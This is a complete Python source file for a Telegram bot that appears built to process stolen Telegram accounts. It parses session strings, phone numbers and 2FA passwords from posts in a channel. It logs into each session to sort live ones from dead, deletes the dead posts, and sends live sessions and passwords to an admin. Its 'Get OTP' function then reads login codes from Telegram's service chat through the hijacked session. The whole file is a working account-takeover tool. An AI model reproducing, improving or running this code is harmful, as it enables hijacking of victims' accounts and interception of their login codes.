import asyncio
import json
import os
import re
import threading
import time
from flask import Flask
import telebot
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton
from telethon import TelegramClient
from telethon.sessions import StringSession
from telethon.errors import AuthKeyUnregisteredError, UserDeactivatedBanError, FloodWaitError

# ================= ENV CONFIG =================
BOT_TOKEN = os.environ.get("BOT_TOKEN", "").strip()
API_ID = int(os.environ.get("API_ID", "0").strip())
API_HASH = os.environ.get("API_HASH", "").strip()
CHANNEL_ID = int(os.environ.get("CHANNEL_ID", "0").strip())
ADMIN_ID = int(os.environ.get("ADMIN_ID", "0").strip())
SCANNER_SESSION = os.environ.get("SCANNER_SESSION", "").strip()
PORT = int(os.environ.get("PORT", "10000").strip())

STATE_FILE = "runtime_state.json"
MAX_CONCURRENT_CHECKS = 3

bot = telebot.TeleBot(BOT_TOKEN)
app = Flask(__name__)

loop = asyncio.new_event_loop()


def run_loop(target_loop):
    asyncio.set_event_loop(target_loop)
    target_loop.run_forever()


threading.Thread(target=run_loop, args=(loop,), daemon=True).start()


# ================= FLASK HEALTH CHECK =================
@app.route("/")
def health_check():
    return "Bot is running!", 200


def run_flask():
    app.run(host="0.0.0.0", port=PORT)


# ================= NORMAL FILE STATE =================
def load_state():
    default_state = {
        "is_busy": False,
        "last_found": None,
        "last_scanned_msg_id": 0,
        "input_mode": None,  # None | "set_start_id" | "delete_heart_after_id"
        "live_count": 0,
        "dead_count": 0,
    }
    if not os.path.exists(STATE_FILE):
        return default_state
    try:
        with open(STATE_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
            if isinstance(data, dict):
                return {
                    "is_busy": bool(data.get("is_busy", False)),
                    "last_found": data.get("last_found"),
                    "last_scanned_msg_id": int(data.get("last_scanned_msg_id", 0) or 0),
                    "input_mode": data.get("input_mode"),
                    "live_count": int(data.get("live_count", 0) or 0),
                    "dead_count": int(data.get("dead_count", 0) or 0),
                }
    except Exception:
        pass
    return default_state


def save_state(state):
    with open(STATE_FILE, "w", encoding="utf-8") as f:
        json.dump(state, f, indent=2, ensure_ascii=False)


# ================= PARSING HELPERS =================
def parse_session_from_text(text):
    if not text or "Session:" not in text:
        return None, None, None

    phone_match = re.search(r"(\+\d{8,15})", text)
    phone = phone_match.group(1).strip() if phone_match else "Unknown"

    pass_match = re.search(r"(?:🔒\s*)?Pass\s*:\s*([^\r\n]+)", text, re.IGNORECASE)
    password = pass_match.group(1).strip() if pass_match else None
    if password and password.lower() in ("none", "null", "n/a", "-"):
        password = None

    after_key = text.split("Session:", 1)[1].strip()
    if not after_key:
        return None, None, None

    session_parts = []
    for line in after_key.splitlines():
        token = line.strip().strip("`\"'()[]")
        if not token:
            if session_parts:
                break
            continue
        if re.fullmatch(r"[A-Za-z0-9_\-=+/]+", token):
            session_parts.append(token)
        else:
            if session_parts:
                break

    session_str = "".join(session_parts).strip()
    if len(session_str) < 100:
        return None, None, None

    return phone, session_str, password


def build_string_session(session_str):
    if not session_str or not isinstance(session_str, str):
        return None
    cleaned = re.sub(r"\s+", "", session_str).strip()
    if len(cleaned) < 100:
        return None
    try:
        return StringSession(cleaned)
    except Exception:
        return None


def extract_otp_code(raw_text):
    if not raw_text:
        return None
    match = re.search(r"\b(\d{5})\b", raw_text)
    if match:
        return match.group(1)
    fallback = re.search(r"\b(\d{4,6})\b", raw_text)
    return fallback.group(1) if fallback else None


def resolve_peer(chat_id):
    if isinstance(chat_id, int) and chat_id > 0:
        return int(f"-100{chat_id}")
    return chat_id


# ================= KEYBOARDS =================
def main_menu_keyboard():
    kb = InlineKeyboardMarkup()
    kb.add(InlineKeyboardButton("⚡ Check All Unchecked", callback_data="check_unchecked"))
    kb.add(InlineKeyboardButton("🗑️ Delete ❤️ Messages", callback_data="ask_delete_heart"))
    kb.add(InlineKeyboardButton("✏️ Set Start After ID", callback_data="ask_set_id"))
    kb.add(InlineKeyboardButton("♻️ Reset Counters", callback_data="reset_counters"))
    return kb


def active_session_keyboard():
    kb = InlineKeyboardMarkup()
    kb.add(InlineKeyboardButton("📩 Get OTP", callback_data="get_otp"))
    kb.add(InlineKeyboardButton("⚡ Check All Unchecked", callback_data="check_unchecked"))
    kb.add(InlineKeyboardButton("🗑️ Delete ❤️ Messages", callback_data="ask_delete_heart"))
    kb.add(InlineKeyboardButton("✏️ Set Start After ID", callback_data="ask_set_id"))
    return kb


def number_input_keyboard(reset_callback=None):
    kb = InlineKeyboardMarkup()
    if reset_callback:
        kb.add(InlineKeyboardButton("♻️ Reset ID to 0", callback_data=reset_callback))
    kb.add(InlineKeyboardButton("⬅️ Back to Menu", callback_data="back_menu"))
    return kb


# ================= REACTION HELPERS =================
def has_heart_reaction(msg):
    """Returns True ONLY if message has a heart reaction (❤️ / ❤)."""
    reactions = getattr(msg, "reactions", None)
    if not reactions:
        return False
    results = getattr(reactions, "results", None) or []
    for r in results:
        emoticon = getattr(getattr(r, "reaction", None), "emoticon", None)
        if not emoticon:
            continue
        if emoticon.replace("\ufe0f", "") == "❤":
            return True
    return False


def has_any_reaction(msg):
    """Returns True if message already has any reaction (including ❤️ or 👍)."""
    reactions = getattr(msg, "reactions", None)
    if not reactions:
        return False
    results = getattr(reactions, "results", None) or []
    return len(results) > 0


# ================= TELETHON ACTIONS =================
async def delete_messages_safely(scanner_client, entity, msg_ids):
    """Deletes messages in batches of 100 and returns count of deleted messages."""
    deleted_total = 0
    for i in range(0, len(msg_ids), 100):
        chunk = msg_ids[i : i + 100]
        try:
            await scanner_client.delete_messages(entity, chunk)
            deleted_total += len(chunk)
            await asyncio.sleep(0.4)
        except FloodWaitError as e:
            wait_sec = min(int(getattr(e, "seconds", 5) or 5), 30)
            await asyncio.sleep(wait_sec)
            try:
                await scanner_client.delete_messages(entity, chunk)
                deleted_total += len(chunk)
            except Exception as inner_e:
                print(f"Delete retry failed: {inner_e}")
        except Exception as e:
            print(f"Delete batch error: {e}")
    return deleted_total


async def delete_heart_messages_task(chat_id, after_msg_id=0):
    """
    Deletes ONLY messages that have ❤️ reaction (after after_msg_id if > 0).
    Never deletes 👍 messages or messages with no reaction.
    """
    state = load_state()
    if state.get("is_busy"):
        bot.send_message(ADMIN_ID, "⚠️ Another operation is currently running. Please wait.")
        return

    state["is_busy"] = True
    state["input_mode"] = None
    save_state(state)

    scanner_sess_obj = build_string_session(SCANNER_SESSION)
    if not scanner_sess_obj:
        cur = load_state()
        cur["is_busy"] = False
        save_state(cur)
        bot.send_message(ADMIN_ID, "❌ SCANNER_SESSION is invalid or missing.", reply_markup=main_menu_keyboard())
        return

    scanner = TelegramClient(
        scanner_sess_obj,
        API_ID,
        API_HASH,
        connection_retries=1,
        request_retries=1,
        timeout=15,
    )

    try:
        await scanner.connect()
        if not await scanner.is_user_authorized():
            bot.send_message(ADMIN_ID, "❌ SCANNER_SESSION is not authorized.", reply_markup=main_menu_keyboard())
            return

        await scanner.get_dialogs()
        entity = await scanner.get_entity(resolve_peer(chat_id))

        iter_kwargs = {"reverse": True}
        if after_msg_id > 0:
            iter_kwargs["min_id"] = after_msg_id

        heart_msg_ids = []
        async for msg in scanner.iter_messages(entity, **iter_kwargs):
            if msg and has_heart_reaction(msg):
                heart_msg_ids.append(msg.id)

        deleted_count = 0
        if heart_msg_ids:
            deleted_count = await delete_messages_safely(scanner, entity, heart_msg_ids)

        cur = load_state()
        bot.send_message(
            ADMIN_ID,
            f"🗑️ *Delete ❤️ Completed!*\n\n"
            f"📍 *After Message ID:* `{after_msg_id}`\n"
            f"💔 *Matched ❤️ Messages:* `{len(heart_msg_ids)}`\n"
            f"✅ *Deleted Messages:* `{deleted_count}`\n"
            f"🛡️ *👍 & No-Reaction Messages:* `Untouched`\n\n"
            f"📊 *Total Live:* `{cur.get('live_count', 0)}` | *Total Dead:* `{cur.get('dead_count', 0)}`",
            parse_mode="Markdown",
            reply_markup=main_menu_keyboard(),
        )

    except Exception as e:
        bot.send_message(
            ADMIN_ID,
            f"❌ Failed to delete ❤️ messages:\n`{e}`",
            parse_mode="Markdown",
            reply_markup=main_menu_keyboard(),
        )
    finally:
        try:
            if scanner.is_connected():
                await scanner.disconnect()
        except Exception:
            pass
        cur = load_state()
        cur["is_busy"] = False
        save_state(cur)


async def check_target_session(session_str, semaphore):
    async with semaphore:
        sess_obj = build_string_session(session_str)
        if not sess_obj:
            return False, None

        client = TelegramClient(
            sess_obj,
            API_ID,
            API_HASH,
            connection_retries=0,
            request_retries=0,
            timeout=8,
        )
        try:
            await asyncio.wait_for(client.connect(), timeout=10)
            if not await asyncio.wait_for(client.is_user_authorized(), timeout=6):
                return False, None
            me = await asyncio.wait_for(client.get_me(), timeout=6)
            phone = f"+{me.phone}" if me and getattr(me, "phone", None) else None
            return True, phone
        except (AuthKeyUnregisteredError, UserDeactivatedBanError, asyncio.TimeoutError):
            return False, None
        except Exception as e:
            print(f"Session check error: {e}")
            return False, None
        finally:
            try:
                if client.is_connected():
                    await asyncio.wait_for(client.disconnect(), timeout=4)
            except Exception:
                pass


async def check_all_unchecked_task(chat_id):
    """
    Scans all unchecked messages (no reactions) after last_scanned_msg_id.
    - Live session: NO reaction added; sent to admin with password (if any) and stops at first live session.
    - Dead session: NO ❤️ reaction added; deletes the dead session message directly from channel.
    """
    state = load_state()
    if state.get("is_busy"):
        bot.send_message(ADMIN_ID, "⚠️ Another operation is currently running. Please wait.")
        return

    state["is_busy"] = True
    state["input_mode"] = None
    save_state(state)

    scanner_sess_obj = build_string_session(SCANNER_SESSION)
    if not scanner_sess_obj:
        cur = load_state()
        cur["is_busy"] = False
        save_state(cur)
        bot.send_message(ADMIN_ID, "❌ SCANNER_SESSION is invalid or missing.", reply_markup=main_menu_keyboard())
        return

    scanner = TelegramClient(
        scanner_sess_obj,
        API_ID,
        API_HASH,
        connection_retries=1,
        request_retries=1,
        timeout=15,
    )

    start_after_id = int(state.get("last_scanned_msg_id", 0) or 0)
    max_seen_id = start_after_id
    checked_count = 0
    skipped_reacted = 0
    deleted_dead_this_run = 0
    found_live = False

    try:
        await scanner.connect()
        if not await scanner.is_user_authorized():
            bot.send_message(ADMIN_ID, "❌ SCANNER_SESSION is not authorized.", reply_markup=main_menu_keyboard())
            return

        await scanner.get_dialogs()
        entity = await scanner.get_entity(resolve_peer(chat_id))

        iter_kwargs = {"reverse": True}
        if start_after_id > 0:
            iter_kwargs["min_id"] = start_after_id

        unchecked_candidates = []
        async for msg in scanner.iter_messages(entity, **iter_kwargs):
            if msg.id > max_seen_id:
                max_seen_id = msg.id
            if not (msg.text or msg.message):
                continue
            if has_any_reaction(msg):
                skipped_reacted += 1
                continue
            raw_text = msg.text or msg.message or ""
            parsed_phone, target_session, password = parse_session_from_text(raw_text)
            if target_session:
                unchecked_candidates.append((msg, parsed_phone, target_session, password))

        semaphore = asyncio.Semaphore(MAX_CONCURRENT_CHECKS)
        batch_size = 6

        for i in range(0, len(unchecked_candidates), batch_size):
            batch = unchecked_candidates[i : i + batch_size]
            tasks = [check_target_session(item[2], semaphore) for item in batch]
            results = await asyncio.gather(*tasks)

            dead_msgs_in_batch = []

            for (msg, parsed_phone, target_session, password), (is_alive, real_phone) in zip(batch, results):
                checked_count += 1
                final_phone = real_phone or parsed_phone or "Unknown"

                if is_alive:
                    found_live = True
                    cur = load_state()
                    cur["live_count"] = int(cur.get("live_count", 0) or 0) + 1
                    cur["last_found"] = {
                        "phone": final_phone,
                        "session": target_session,
                        "password": password,
                        "msg_id": msg.id,
                    }
                    cur["last_scanned_msg_id"] = max(int(cur.get("last_scanned_msg_id", 0) or 0), msg.id)
                    save_state(cur)

                    # Delete any dead messages collected before this live session
                    if dead_msgs_in_batch:
                        deleted_now = await delete_messages_safely(scanner, entity, dead_msgs_in_batch)
                        deleted_dead_this_run += deleted_now
                        cur2 = load_state()
                        cur2["dead_count"] = int(cur2.get("dead_count", 0) or 0) + deleted_now
                        save_state(cur2)

                    cur_final = load_state()
                    pass_line = f"🔒 *Password:* `{password}`\n" if password else "🔒 *Password:* `None`\n"

                    bot.send_message(
                        ADMIN_ID,
                        f"✅ *Live Session Found! (No Reaction Added)*\n\n"
                        f"📱 *Phone:* `{final_phone}`\n"
                        f"{pass_line}"
                        f"🔑 *Session String:*\n`{target_session}`\n\n"
                        f"🗑️ *Dead Deleted This Run:* `{deleted_dead_this_run}`\n"
                        f"🧪 *Checked This Run:* `{checked_count}`\n"
                        f"⏭ *Skipped (Reacted):* `{skipped_reacted}`\n"
                        f"📊 *Total Live:* `{cur_final['live_count']}` | *Total Dead:* `{cur_final['dead_count']}`\n\n"
                        f"Send login OTP to this number, then tap *Get OTP* below.",
                        parse_mode="Markdown",
                        reply_markup=active_session_keyboard(),
                    )
                    break
                else:
                    dead_msgs_in_batch.append(msg.id)

            if found_live:
                break

            if dead_msgs_in_batch:
                deleted_now = await delete_messages_safely(scanner, entity, dead_msgs_in_batch)
                deleted_dead_this_run += deleted_now
                cur_dead = load_state()
                cur_dead["dead_count"] = int(cur_dead.get("dead_count", 0) or 0) + deleted_now
                save_state(cur_dead)

        if not found_live:
            cur_end = load_state()
            cur_end["last_scanned_msg_id"] = max(int(cur_end.get("last_scanned_msg_id", 0) or 0), max_seen_id)
            save_state(cur_end)

            bot.send_message(
                ADMIN_ID,
                f"ℹ️ *Unchecked Scan Completed (No Live Session Found)*\n\n"
                f"🗑️ *Dead Deleted This Run:* `{deleted_dead_this_run}`\n"
                f"🧪 *Checked This Run:* `{checked_count}`\n"
                f"⏭ *Skipped (Reacted):* `{skipped_reacted}`\n"
                f"📊 *Total Live:* `{cur_end['live_count']}` | *Total Dead:* `{cur_end['dead_count']}`\n"
                f"📍 *Checkpoint ID:* `{cur_end['last_scanned_msg_id']}`",
                parse_mode="Markdown",
                reply_markup=main_menu_keyboard(),
            )

    except Exception as e:
        bot.send_message(
            ADMIN_ID,
            f"❌ Error while checking sessions:\n`{e}`",
            parse_mode="Markdown",
            reply_markup=main_menu_keyboard(),
        )
    finally:
        try:
            if scanner.is_connected():
                await scanner.disconnect()
        except Exception:
            pass
        cur_fin = load_state()
        cur_fin["is_busy"] = False
        save_state(cur_fin)


async def fetch_latest_777000_otp(session_str):
    sess_obj = build_string_session(session_str)
    if not sess_obj:
        return None, "Invalid session string format."

    client = TelegramClient(
        sess_obj,
        API_ID,
        API_HASH,
        connection_retries=1,
        request_retries=1,
        timeout=15,
    )
    try:
        await client.connect()
        if not await client.is_user_authorized():
            return None, "This session is no longer active."

        deadline = time.time() + 25
        while time.time() < deadline:
            messages = await client.get_messages(777000, limit=5)
            for m in messages or []:
                raw = m.message or m.raw_text or ""
                code = extract_otp_code(raw)
                if code:
                    return code, raw
            await asyncio.sleep(2)

        return None, "No OTP found from 777000 yet. Send OTP to the number first, then tap Get OTP."
    except Exception as e:
        return None, f"Failed to fetch OTP: {e}"
    finally:
        try:
            if client.is_connected():
                await client.disconnect()
        except Exception:
            pass


# ================= BOT HANDLERS =================
def format_status_text(state):
    cp = state.get("last_scanned_msg_id", 0)
    live_c = state.get("live_count", 0)
    dead_c = state.get("dead_count", 0)
    return (
        f"👋 *Session Manager Control Panel*\n\n"
        f"🟢 *Live Sessions:* `{live_c}`\n"
        f"🔴 *Dead Sessions:* `{dead_c}`\n"
        f"📍 *Start-After ID:* `{cp}` (next scan from `{cp + 1}`)"
    )


@bot.message_handler(commands=["start"])
def handle_start(message):
    if message.from_user.id != ADMIN_ID:
        return
    state = load_state()
    state["input_mode"] = None
    save_state(state)
    bot.reply_to(
        message,
        format_status_text(state),
        parse_mode="Markdown",
        reply_markup=main_menu_keyboard(),
    )


@bot.callback_query_handler(func=lambda call: call.data == "check_unchecked")
def callback_check_unchecked(call):
    if call.from_user.id != ADMIN_ID:
        return
    bot.answer_callback_query(call.id, "Checking unchecked sessions...")
    bot.send_message(
        ADMIN_ID,
        "⚡ Checking all unchecked sessions (no reaction on live, auto-delete dead)...",
    )
    asyncio.run_coroutine_threadsafe(check_all_unchecked_task(CHANNEL_ID), loop)


@bot.callback_query_handler(func=lambda call: call.data == "ask_delete_heart")
def callback_ask_delete_heart(call):
    if call.from_user.id != ADMIN_ID:
        return
    state = load_state()
    state["input_mode"] = "delete_heart_after_id"
    save_state(state)

    bot.answer_callback_query(call.id, "Enter Message ID")
    bot.send_message(
        ADMIN_ID,
        "🗑️ *Delete ❤️ Messages*\n\n"
        "Send a Message ID to delete all ❤️ messages *below/after* that ID (for example: `1500`).\n"
        "Send `0` to delete ❤️ messages from the entire channel.\n\n"
        "⚠️ Only ❤️ messages will be deleted. 👍 and un-reacted messages will stay safe.",
        parse_mode="Markdown",
        reply_markup=number_input_keyboard(reset_callback="delete_heart_all_now"),
    )


@bot.callback_query_handler(func=lambda call: call.data == "delete_heart_all_now")
def callback_delete_heart_all_now(call):
    if call.from_user.id != ADMIN_ID:
        return
    bot.answer_callback_query(call.id, "Deleting all ❤️ messages...")
    bot.send_message(ADMIN_ID, "🗑️ Deleting all ❤️ messages across the channel...")
    asyncio.run_coroutine_threadsafe(delete_heart_messages_task(CHANNEL_ID, after_msg_id=0), loop)


@bot.callback_query_handler(func=lambda call: call.data == "ask_set_id")
def callback_ask_set_id(call):
    if call.from_user.id != ADMIN_ID:
        return
    state = load_state()
    state["input_mode"] = "set_start_id"
    save_state(state)

    bot.answer_callback_query(call.id, "Enter start-after Message ID")
    bot.send_message(
        ADMIN_ID,
        f"✏️ *Set Start-After Message ID*\n"
        f"Current ID: `{state.get('last_scanned_msg_id', 0)}`\n\n"
        f"Send only the numeric Message ID (for example: `1542`).\n"
        f"Scanning will start from the message *after* this ID.",
        parse_mode="Markdown",
        reply_markup=number_input_keyboard(reset_callback="reset_msg_id"),
    )


@bot.callback_query_handler(func=lambda call: call.data == "reset_msg_id")
def callback_reset_msg_id(call):
    if call.from_user.id != ADMIN_ID:
        return
    state = load_state()
    state["last_scanned_msg_id"] = 0
    state["input_mode"] = None
    save_state(state)

    bot.answer_callback_query(call.id, "Start-After ID reset to 0")
    bot.send_message(
        ADMIN_ID,
        "♻️ Start-After Message ID reset to `0`.",
        parse_mode="Markdown",
        reply_markup=main_menu_keyboard(),
    )


@bot.callback_query_handler(func=lambda call: call.data == "reset_counters")
def callback_reset_counters(call):
    if call.from_user.id != ADMIN_ID:
        return
    state = load_state()
    state["live_count"] = 0
    state["dead_count"] = 0
    state["input_mode"] = None
    save_state(state)

    bot.answer_callback_query(call.id, "Live & Dead counters reset")
    bot.send_message(
        ADMIN_ID,
        "♻️ Live and Dead counters have been reset to `0`.",
        parse_mode="Markdown",
        reply_markup=main_menu_keyboard(),
    )


@bot.callback_query_handler(func=lambda call: call.data == "back_menu")
def callback_back_menu(call):
    if call.from_user.id != ADMIN_ID:
        return
    state = load_state()
    state["input_mode"] = None
    save_state(state)
    bot.answer_callback_query(call.id, "Menu")
    bot.send_message(
        ADMIN_ID,
        format_status_text(state),
        parse_mode="Markdown",
        reply_markup=main_menu_keyboard(),
    )


@bot.message_handler(
    func=lambda m: m.from_user and m.from_user.id == ADMIN_ID and load_state().get("input_mode") is not None,
    content_types=["text"],
)
def handle_numeric_input(message):
    raw = (message.text or "").strip()
    if not raw.isdigit():
        bot.reply_to(
            message,
            "❌ Please send a valid positive number only (for example: `1542` or `0`).",
            parse_mode="Markdown",
            reply_markup=number_input_keyboard(),
        )
        return

    val = int(raw)
    state = load_state()
    mode = state.get("input_mode")
    state["input_mode"] = None

    if mode == "set_start_id":
        state["last_scanned_msg_id"] = val
        save_state(state)
        bot.reply_to(
            message,
            f"✅ Start-After Message ID set to `{val}`!\n"
            f"⏭ Next scan will start from message ID `{val + 1}` onwards.",
            parse_mode="Markdown",
            reply_markup=main_menu_keyboard(),
        )
    elif mode == "delete_heart_after_id":
        save_state(state)
        bot.reply_to(
            message,
            f"🗑️ Deleting ❤️ messages after ID `{val}`...",
            parse_mode="Markdown",
        )
        asyncio.run_coroutine_threadsafe(delete_heart_messages_task(CHANNEL_ID, after_msg_id=val), loop)


@bot.callback_query_handler(func=lambda call: call.data == "get_otp")
def callback_get_otp(call):
    if call.from_user.id != ADMIN_ID:
        return

    state = load_state()
    last_found = state.get("last_found")
    if not last_found or not last_found.get("session"):
        bot.answer_callback_query(call.id, "No active session selected.", show_alert=True)
        return

    bot.answer_callback_query(call.id, "Fetching OTP from 777000...")
    wait_msg = bot.send_message(
        ADMIN_ID,
        f"⏳ Fetching OTP from `777000` for `{last_found['phone']}`...",
        parse_mode="Markdown",
    )

    async def _run_otp():
        code, raw = await fetch_latest_777000_otp(last_found["session"])
        password = last_found.get("password")
        pass_line = f"🔒 *Password:* `{password}`\n" if password else "🔒 *Password:* `None`\n"

        if code:
            bot.edit_message_text(
                chat_id=ADMIN_ID,
                message_id=wait_msg.message_id,
                text=(
                    f"🔐 *OTP Received!*\n\n"
                    f"📱 *Phone:* `{last_found['phone']}`\n"
                    f"🔢 *OTP:* `{code}`\n"
                    f"{pass_line}\n"
                    f"📩 *Message:*\n{raw}"
                ),
                parse_mode="Markdown",
                reply_markup=active_session_keyboard(),
            )
        else:
            bot.edit_message_text(
                chat_id=ADMIN_ID,
                message_id=wait_msg.message_id,
                text=f"⚠️ {raw}",
                reply_markup=active_session_keyboard(),
            )

    asyncio.run_coroutine_threadsafe(_run_otp(), loop)


def start_polling_forever():
    while True:
        try:
            bot.infinity_polling(skip_pending=True)
        except Exception as e:
            print(f"Polling error: {e}")
            time.sleep(3)


if __name__ == "__main__":
    if not all([BOT_TOKEN, API_ID, API_HASH, CHANNEL_ID, ADMIN_ID, SCANNER_SESSION]):
        print("ERROR: Missing environment variables.")
    threading.Thread(target=run_flask, daemon=True).start()
    print("Bot is running...")
    start_polling_forever()
